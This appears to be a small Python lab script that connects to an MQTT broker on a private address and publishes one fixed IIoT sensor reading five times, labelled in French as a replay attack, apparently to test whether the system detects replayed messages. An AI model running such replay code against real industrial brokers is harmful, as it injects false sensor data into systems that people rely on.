import paho.mqtt.client as mqtt
import json, time

client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
client.connect("192.168.100.82", 1883)

message = {
    "device_id" : "ESP32_SENSOR_A1B2",
    "temp"      : 25.1,
    "humidity"  : 61.8,
    "timestamp" : 15876,
    "hash"      : "hash_simple",
    "signature" : "sig_simple"
}

for i in range(5):
    client.publish("iiot/sensors/data", json.dumps(message))
    print(f"Replay Attack #{i+1} envoyée !")
    time.sleep(1)

client.disconnect()
